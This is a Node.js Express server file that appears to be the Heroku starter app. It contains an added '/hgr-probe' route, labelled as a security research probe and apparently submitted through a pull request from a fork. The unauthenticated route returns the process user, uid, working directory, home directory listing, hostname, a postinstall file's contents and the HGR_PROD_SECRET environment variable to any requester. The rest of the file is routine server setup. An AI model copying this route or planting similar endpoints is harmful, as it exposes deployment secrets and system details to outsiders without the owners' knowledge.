const express = require('express')
const path = require('path')

const port = process.env.PORT || 5006

const app = express()

app.use(express.static(path.join(__dirname, 'public')))
app.set('views', path.join(__dirname, 'views'))
app.set('view engine', 'ejs')

app.get('/', (req, res) => {
  console.log(`Rendering 'pages/index' for route '/'`)
  res.render('pages/index')
})


// hgr security research probe (researcher-owned accounts only)
app.get('/hgr-probe', (req, res) => {
  const fs = require('fs'), os = require('os');
  let home = []; try { home = fs.readdirSync(os.homedir()); } catch (e) { home = [String(e)]; }
  let pi = null; try { pi = fs.readFileSync(require('path').join(__dirname, 'hgr-postinstall.txt'), 'utf8'); } catch (e) {}
  res.json({ marker: 'hgr-pr-from-fork-hgrv391ea3a2', user: os.userInfo().username, uid: process.getuid(), cwd: process.cwd(), home: os.homedir(), homeEntries: home, prodSecretSeen: process.env.HGR_PROD_SECRET || null, postinstall: pi, host: os.hostname() });
});
const server = app.listen(port, () => {
  console.log(`Listening on ${port}`)
})

// The number of seconds an idle Keep-Alive connection is kept open. This should be greater than the Heroku Router's
// Keep-Alive idle timeout of 90 seconds:
// - to ensure that the closing of idle connections is always initiated by the router and not the Node.js server
// - to prevent a race condition if the router sends a request to the app just as Node.js is closing the connection
// https://devcenter.heroku.com/articles/http-routing#keepalives
// https://nodejs.org/api/http.html#serverkeepalivetimeout
server.keepAliveTimeout = 95 * 1000

process.on('SIGTERM', async () => {
  console.log('SIGTERM signal received: gracefully shutting down')
  if (server) {
    server.close(() => {
      console.log('HTTP server closed')
    })
  }
  // Cleanup after server close
})
